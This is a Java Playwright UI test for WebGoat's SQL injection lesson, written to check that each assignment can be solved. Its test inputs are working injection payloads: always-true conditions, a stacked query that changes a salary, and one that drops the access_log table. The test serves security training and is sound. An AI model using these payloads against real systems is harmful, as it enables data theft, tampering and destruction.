/*
 * SPDX-FileCopyrightText: Copyright © 2026 WebGoat authors
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
package org.owasp.webgoat.playwright.webgoat.lessons;

import static com.microsoft.playwright.assertions.PlaywrightAssertions.assertThat;

import com.microsoft.playwright.Browser;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.CsvSource;
import org.owasp.webgoat.playwright.webgoat.PlaywrightTest;
import org.owasp.webgoat.playwright.webgoat.helpers.Authentication;
import org.owasp.webgoat.playwright.webgoat.pages.lessons.AssignmentPage;

class SqlInjectionIntroLessonUITest extends PlaywrightTest {

  private AssignmentPage lesson;

  @BeforeEach
  void openLesson(Browser browser) {
    lesson = new AssignmentPage(Authentication.sylvester(browser));
    lesson.openReset("SqlInjection");
  }

  @AfterEach
  void noPageErrors() {
    lesson.assertNoPageErrors();
  }

  @ParameterizedTest(name = "page {0}")
  @CsvSource(
      delimiter = '|',
      quoteCharacter = '~',
      textBlock =
          """
          2 | select department from employees where last_name='Franco'
          3 | update employees set department='Sales' where last_name='Barnett'
          4 | alter table employees add column phone varchar(20)
          5 | grant select on grant_rights to unauthorized_user
          """)
  @DisplayName("the right query solves the assignment")
  void runQuery(int pageNumber, String query) {
    lesson.goToPage(pageNumber);
    lesson.field("query").fill("wrong");
    lesson.button("Submit").click();
    assertThat(lesson.output().or(lesson.feedback()).first()).isVisible();
    lesson.assertNotSolved(pageNumber);

    lesson.field("query").fill(query);
    lesson.button("Submit").click();

    lesson.assertSolved(pageNumber);
  }

  @Test
  @DisplayName("the example query shows the username while typing")
  void previewQuery() {
    lesson.goToPage(6);
    var input = lesson.getVisibleLessonPage().locator("#preview-input");
    input.pressSequentially("Smith' or '1'='1");

    assertThat(lesson.getVisibleLessonPage().locator("#input-preview"))
        .hasText("Smith' or '1'='1");
  }

  @Test
  @DisplayName("a condition that is always true returns all users")
  void stringInjection() {
    lesson.goToPage(9);
    lesson.field("account").selectOption("Smith");
    lesson.button("Get Account Info").click();
    assertThat(lesson.feedback()).isVisible();
    lesson.assertNotSolved(9);

    lesson.field("account").selectOption("Smith'");
    lesson.field("operator").selectOption("or");
    lesson.field("injection").selectOption("'1' = '1");
    lesson.button("Get Account Info").click();

    assertThat(lesson.feedback()).containsText("Snow");
    lesson.assertSolved(9);
  }

  @Test
  @DisplayName("a numeric field returns all users")
  void numericInjection() {
    lesson.goToPage(10);
    lesson.field("login_count").fill("0");
    lesson.field("userid").fill("1");
    lesson.button("Get Account Info").click();
    assertThat(lesson.feedback()).isVisible();
    lesson.assertNotSolved(10);

    lesson.field("userid").fill("1 or 1=1");
    lesson.button("Get Account Info").click();

    assertThat(lesson.feedback()).containsText("Snow");
    lesson.assertSolved(10);
  }

  @Test
  @DisplayName("the employee form shows all salaries, changes one and deletes the log")
  void confidentialityIntegrityAvailability() {
    lesson.goToPage(11);
    employee("Smith", "3SL99A");
    assertThat(lesson.output().locator("table tr")).hasCount(2);
    lesson.assertNotSolved(11);
    employee("Smith", "' or '1'='1");
    assertThat(lesson.output().locator("table tr")).hasCount(6);
    lesson.assertSolved(11);

    lesson.goToPage(12);
    employee("Smith", "3SL99A'; update employees set salary=100000 where last_name='Smith");
    assertThat(lesson.output().locator("table")).containsText("100000");
    lesson.assertSolved(12);

    lesson.goToPage(13);
    lesson.field("action_string").fill("update");
    lesson.button("Search logs").click();
    assertThat(lesson.output().locator("table")).isVisible();
    lesson.assertNotSolved(13);
    lesson.field("action_string").fill("%'; drop table access_log; --");
    lesson.button("Search logs").click();
    lesson.assertSolved(13);
  }

  private void employee(String name, String tan) {
    lesson.field("name").fill(name);
    lesson.field("auth_tan").fill(tan);
    lesson.button("Get department").click();
  }
}
